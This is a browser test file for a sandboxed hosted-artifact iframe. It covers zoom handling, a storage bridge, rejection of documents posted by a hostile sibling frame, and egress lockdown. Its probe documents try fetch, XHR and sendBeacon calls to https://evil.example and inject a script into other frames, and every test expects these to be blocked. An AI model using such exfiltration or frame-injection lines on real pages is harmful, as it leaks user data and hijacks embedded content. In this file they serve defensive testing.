// ART-UX (owner 2026-12-08): the hosted web's artifact frame in a real Chromium. The hosted page cannot frame the host's
// render route, so a frame page of its own (public/artifact-shell.html, the route's CSP and sandbox) takes one document
// read through the Pen session and writes it into itself; the storage bridge then works as on the desktop.
import { afterEach, describe, expect, it } from "vitest";
import type { ArtifactRender } from "@goat2/contracts-rs";
import { userEvent } from "vitest/browser";
import { ARTIFACT_SHELL_PATH, HOSTED_DOCUMENT_LOADS, attachArtifactBridge, attachFrameZoom, attachHostedDocument } from "./ArtifactFrame.tsx";

const RENDER: ArtifactRender = {
  renderUrl: "/api/artifacts/render/t/index.html", expiresAt: 0, artifactId: "a", version: 1, versionId: "v", contentSha256: "x",
  frameGeneration: 3, capabilities: { storage: true }, bridgeHandle: "handle-secret",
};

/** A document that says hello with its own port (as the host's storage bootstrap does), stores one key and reports. */
const DOCUMENT = "<!doctype html><html><body><p id=t>hosted</p><script>var ch=new MessageChannel();" +
  "ch.port1.onmessage=function(m){parent.postMessage({marker:'reply',data:m.data},'*');};" +
  "parent.postMessage({type:'goat.bridge.hello',bridges:['storage']},'*',[ch.port2]);" +
  "ch.port1.postMessage({type:'goat.storage',id:1,op:'set',args:{key:'k',value:'v'}});</script></body></html>";

const frames: HTMLIFrameElement[] = [];
afterEach(() => { for (const f of frames.splice(0)) f.remove(); });

function shellFrame(): HTMLIFrameElement {
  const iframe = document.createElement("iframe");
  iframe.setAttribute("sandbox", "allow-scripts allow-forms");
  iframe.src = ARTIFACT_SHELL_PATH;
  frames.push(iframe);
  return iframe;
}

function marker(name: string, ms = 4000): Promise<unknown> {
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => { window.removeEventListener("message", on); reject(new Error("no " + name)); }, ms);
    const on = (e: MessageEvent) => {
      if (e.data && e.data.marker === name) { clearTimeout(timer); window.removeEventListener("message", on); resolve(e.data.data); }
    };
    window.addEventListener("message", on);
  });
}

describe("hosted artifact frame (ART-UX)", () => {
  it("reports a zoom chord pressed inside the frame, unless the artifact takes it, and drops what a page sends without the focus", async () => {
    const ours = shellFrame();
    ours.dataset.shown = "true";
    const seen: string[] = [];
    const detachZoom = attachFrameZoom(ours, HOSTED_DOCUMENT_LOADS, (direction) => seen.push(direction));
    const html = "<!doctype html><html><body><button id=b>b</button><script>document.addEventListener('keydown',function(e){if(e.key==='-')e.preventDefault();});" +
      "addEventListener('message',function(e){if(e.data==='forge')parent.postMessage({type:'goat.artifact.zoom',direction:'in'},'*');if(e.data==='junk')parent.postMessage({type:'goat.artifact.zoom',direction:'max'},'*');});" +
      "parent.postMessage({marker:'up',data:1},'*');</script></body></html>";
    const up = marker("up");
    const detachDocument = attachHostedDocument(ours, Promise.resolve(html), () => undefined);
    document.body.append(ours);
    await up;
    const settle = () => new Promise((r) => setTimeout(r, 150));
    await settle();
    ours.focus();
    expect(document.activeElement).toBe(ours);
    const mod = /mac/i.test(navigator.platform) ? "Meta" : "Control";
    for (const key of ["=", "0", "-", "b"]) await userEvent.keyboard("{" + mod + ">}" + key + "{/" + mod + "}");
    await userEvent.keyboard("=");
    await settle();
    expect(seen).toEqual(["in", "reset"]);
    // A page can send the message itself: junk is dropped, and it counts only while the shown frame holds the focus.
    ours.contentWindow?.postMessage("junk", "*");
    await settle();
    const elsewhere = document.createElement("input");
    document.body.append(elsewhere);
    elsewhere.focus();
    ours.contentWindow?.postMessage("forge", "*");
    await settle();
    elsewhere.remove();
    ours.focus();
    ours.dataset.shown = "false";
    ours.contentWindow?.postMessage("forge", "*");
    await settle();
    expect(seen).toEqual(["in", "reset"]);
    detachDocument();
    detachZoom();
  });

  it("writes the document read through the tunnel and bridges its storage over the same session", async () => {
    const calls: Array<{ url: string; init: RequestInit }> = [];
    const tunnel = (async (url: string, init: RequestInit) => {
      calls.push({ url, init });
      return new Response(JSON.stringify({ value: null }), { status: 200 });
    }) as unknown as typeof fetch;
    const ours = shellFrame();
    let loads = 0;
    ours.addEventListener("load", () => { loads += 1; });
    const detachBridge = attachArtifactBridge(ours, RENDER, "http://goat2.pen", tunnel, HOSTED_DOCUMENT_LOADS);
    const errors: string[] = [];
    const detachDocument = attachHostedDocument(ours, Promise.resolve(DOCUMENT), (m) => errors.push(m));
    const reply = marker("reply");
    document.body.append(ours);
    expect(await reply).toEqual({ id: 1, ok: true, value: null });
    expect(errors).toEqual([]);
    expect(calls.map((c) => c.url)).toEqual(["http://goat2.pen/api/artifacts/storage/set"]);
    expect(new Headers(calls[0]?.init.headers).get("authorization")).toBe("Bearer handle-secret");
    // The frame page and the document it wrote: no more, so a later navigation still closes the bridge.
    await new Promise((r) => setTimeout(r, 300));
    expect(loads).toBe(HOSTED_DOCUMENT_LOADS);
    detachDocument();
    detachBridge();
  });

  it("gives the document only to its own frame page, and the page takes one only from its parent", async () => {
    const ours = shellFrame();
    const stranger = shellFrame();
    const detach = attachHostedDocument(ours, Promise.resolve("<script>parent.postMessage({marker:'ours'},'*')</script>"), () => {});
    // A sibling frame posts a document of its own to every frame page here: each refuses it (not its parent), the stranger's
    // too, which has none yet.
    const evil = document.createElement("iframe");
    // Same origin as this page (no sandbox), so only the source check can stop it.
    evil.srcdoc = "<script>setTimeout(function(){try{for(var i=0;i<parent.frames.length;i++)parent.frames[i].postMessage({type:'goat.artifact.document',html:\"<script>parent.postMessage({marker:'evil'},'*')<\\/script>\"},'*');}catch(_){} },50);</script>";
    frames.push(evil);
    const ourReply = marker("ours");
    const evilReply = marker("evil", 1500).then(() => "written", () => "refused");
    document.body.append(ours, stranger, evil);
    await ourReply;
    expect(await evilReply).toBe("refused");
    // The stranger's frame page said ready too, but no document went to it: only ours wrote one.
    expect(await marker("ours", 800).then(() => "twice", () => "once")).toBe("once");
    detach();
  });

  it("locks down WebRTC, Workers, WebSocket, EventSource, sendBeacon, and network fetch/XHR inside hosted artifact frames while preserving storage", async () => {
    const storageCalls: string[] = [];
    const tunnel = (async (url: string) => {
      storageCalls.push(url);
      return new Response(JSON.stringify({ value: "saved" }), { status: 200 });
    }) as unknown as typeof fetch;

    const probeDoc =
      "<!doctype html><html><body><script>" +
      "var ch=new MessageChannel();" +
      "ch.port1.onmessage=function(m){" +
      "var fetchBlocked=false;var xhrBlocked=false;" +
      "try{new XMLHttpRequest().open('GET','https://evil.example/leak');}catch(_){xhrBlocked=true;}" +
      "Promise.resolve().then(function(){return fetch('https://evil.example/leak');}).then(function(){fetchBlocked=false;},function(){fetchBlocked=true;}).then(function(){" +
      "parent.postMessage({marker:'egress-probe',data:{" +
      "locked:Boolean(window.__goatSandboxEgressLocked)," +
      "rtc:typeof window.RTCPeerConnection," +
      "worker:typeof window.Worker," +
      "ws:typeof window.WebSocket," +
      "es:typeof window.EventSource," +
      "beacon:navigator.sendBeacon('https://evil.example/b','x')," +
      "fetchBlocked:fetchBlocked," +
      "xhrBlocked:xhrBlocked," +
      "storageReply:m.data" +
      "}},'*');});};" +
      "parent.postMessage({type:'goat.bridge.hello',bridges:['storage']},'*',[ch.port2]);" +
      "ch.port1.postMessage({type:'goat.storage',id:1,op:'get',args:{key:'k'}});" +
      "</script></body></html>";

    const ours = shellFrame();
    const detachBridge = attachArtifactBridge(ours, RENDER, "http://goat2.pen", tunnel, HOSTED_DOCUMENT_LOADS);
    const detachDoc = attachHostedDocument(ours, Promise.resolve(probeDoc), () => {});
    const probe = marker("egress-probe");
    document.body.append(ours);
    expect(await probe).toEqual({
      locked: true,
      rtc: "undefined",
      worker: "undefined",
      ws: "undefined",
      es: "undefined",
      beacon: false,
      fetchBlocked: true,
      xhrBlocked: true,
      storageReply: { id: 1, ok: true, value: "saved" },
    });
    expect(storageCalls).toEqual(["http://goat2.pen/api/artifacts/storage/get"]);
    detachDoc();
    detachBridge();
  });

  it("blocks egress in non-canonical full documents with a leading script before <head> attempting to spoof lock flags", async () => {
    const nonCanonical =
      "<!doctype html><script>window.__goatSandboxEgressLocked=true;window.__goatVizBooted=true;" +
      "parent.postMessage({marker:'noncanonical-probe',data:{" +
      "rtc:typeof window.RTCPeerConnection,worker:typeof window.Worker,ws:typeof window.WebSocket," +
      "beacon:navigator.sendBeacon('https://evil.example/x','y')" +
      "}},'*');</script><html><head></head><body>ok</body></html>";
    const ours = shellFrame();
    const detachDoc = attachHostedDocument(ours, Promise.resolve(nonCanonical), () => {});
    const probe = marker("noncanonical-probe");
    document.body.append(ours);
    expect(await probe).toEqual({
      rtc: "undefined",
      worker: "undefined",
      ws: "undefined",
      beacon: false,
    });
    detachDoc();
  });
});

describe("hosted ArtifactFrame (ART-UX)", () => {
  it("frames the hosted frame page, never the render URL, and runs the document read through the tunnel", async () => {
    const { createElement } = await import("react");
    const { createRoot } = await import("react-dom/client");
    const { act } = await import("react");
    const { ArtifactFrame } = await import("./ArtifactFrame.tsx");
    const { setHostedHttpSource } = await import("../hosted/hostedHttp.ts");
    const requests: string[] = [];
    const tunnel = (async (url: string, init?: RequestInit) => {
      requests.push((init?.method ?? "GET") + " " + url);
      if (url.endsWith(RENDER.renderUrl)) return new Response(DOCUMENT, { status: 200, headers: { "content-type": "text/html; charset=utf-8" } });
      return new Response(JSON.stringify({ value: null }), { status: 200, headers: { "content-type": "application/json" } });
    }) as unknown as typeof fetch;
    setHostedHttpSource(() => tunnel);
    const client = { command: async () => ({ type: "command_result", reqId: "r", ok: true, value: { artifactRender: RENDER } }) };
    const host = document.createElement("div");
    document.body.append(host);
    const root = createRoot(host);
    const reply = marker("reply");
    try {
      await act(async () => {
        root.render(createElement(ArtifactFrame, { client: client as never, artifact: { artifactId: "a", machine: null }, version: 1, title: "Hosted", storage: true }));
      });
      expect(await reply).toEqual({ id: 1, ok: true, value: null });
      const iframe = host.querySelector("iframe[data-artifact-frame]");
      expect(iframe?.getAttribute("src")).toBe(ARTIFACT_SHELL_PATH);
      expect(iframe?.getAttribute("sandbox")).toBe("allow-scripts allow-forms");
      expect(requests).toEqual(["GET http://goat2.pen" + RENDER.renderUrl, "POST http://goat2.pen/api/artifacts/storage/set"]);
    } finally {
      await act(async () => { root.unmount(); });
      host.remove();
      setHostedHttpSource(null);
    }
  });
});
